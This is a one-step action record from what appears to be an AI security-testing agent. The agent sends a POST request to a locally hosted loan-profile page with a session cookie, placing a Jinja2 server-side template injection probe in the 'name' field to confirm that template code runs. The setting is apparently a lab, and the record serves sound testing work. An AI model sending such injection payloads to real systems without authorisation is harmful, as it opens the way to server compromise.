# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查/home响应是否包含49或错误信息以确认Jinja2语句块是否被执行","directly_call_identifier":"profile_ssti_jinja2_block_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","keyword":"SSTI_CONFIRMED","method":"POST","post-params":"name={%if 7*7==49 %}SSTI_CONFIRMED{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"next_movements":[{"id":"test_other_fields_syntax","op":"doing"}]}
```

